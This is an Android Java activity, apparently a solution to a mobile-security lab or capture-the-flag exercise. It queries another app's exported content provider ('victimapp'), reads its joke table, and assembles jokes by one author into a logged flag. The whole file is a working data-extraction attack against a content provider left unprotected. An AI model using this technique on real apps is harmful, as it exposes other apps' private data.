package com.example.myapplication;

import androidx.appcompat.app.AppCompatActivity;

import android.content.pm.PackageInfo;
import android.content.pm.PackageManager;
import android.content.pm.Signature;
import android.database.Cursor;
import android.net.Uri;
import android.os.Bundle;
import android.util.Log;

public class MainActivity extends AppCompatActivity {

    private static final String TAG = "MOBIOTSEC";
    static final String PROVIDER_NAME = "com.example.victimapp.MyProvider";
    static final String TABLE_NAME = "joke";
    static final String URL = "content://"+ PROVIDER_NAME +"/" + TABLE_NAME;

    @Override
    protected void onCreate(Bundle savedInstanceState) {
        super.onCreate(savedInstanceState);
        setContentView(R.layout.activity_main);

        Signature[] sigs = new Signature[0];
        try {
            PackageInfo packageInfo = this.getPackageManager().getPackageInfo(this.getPackageName(), PackageManager.GET_SIGNING_CERTIFICATES);

            if (packageInfo.signingInfo != null) {
                if (packageInfo.signingInfo.hasMultipleSigners()) {
                    sigs = packageInfo.signingInfo.getApkContentsSigners();
                } else {
                    sigs = packageInfo.signingInfo.getSigningCertificateHistory();
                }
            }
        } catch (PackageManager.NameNotFoundException e) {
            throw new RuntimeException(e);
        }

        for (Signature sig : sigs) {
            Log.i("MOBIOTSEC", "Signature hashcode malicious: " + sig.hashCode());
        }

        Uri contentUri = Uri.parse(URL);

        String[] projection = { "author", "joke" };

        Log.i(TAG,"Cursor Query Start");

        Cursor cursor = getContentResolver().query(
                contentUri,
                projection,
                null,
                null,
                null
        );

        Log.i(TAG,"Cursor Query Done");
        StringBuilder stringBuilder = new StringBuilder();

        if (cursor == null) {
            Log.e(TAG,"Null Cursor Error");
        }
        else if (cursor.getCount() < 1) {
            Log.d(TAG,"Unsuccessful Cursor Search");
        } else {
            while (cursor.moveToNext()) {
                int authorIndex = cursor.getColumnIndex("author");
                String authorValue = cursor.getString(authorIndex);
                Log.i(TAG,"Author: " + authorValue);

                int jokeIndex = cursor.getColumnIndex("joke");
                String jokeValue = cursor.getString(jokeIndex);
                Log.i(TAG,"Joke: " + jokeValue);

                if (authorValue.equals("elosiouk")) {
                    stringBuilder.append(jokeValue);
                }
            }
            cursor.close();
        }
        Log.i(TAG,"Flag: " + stringBuilder.toString());
    }
}
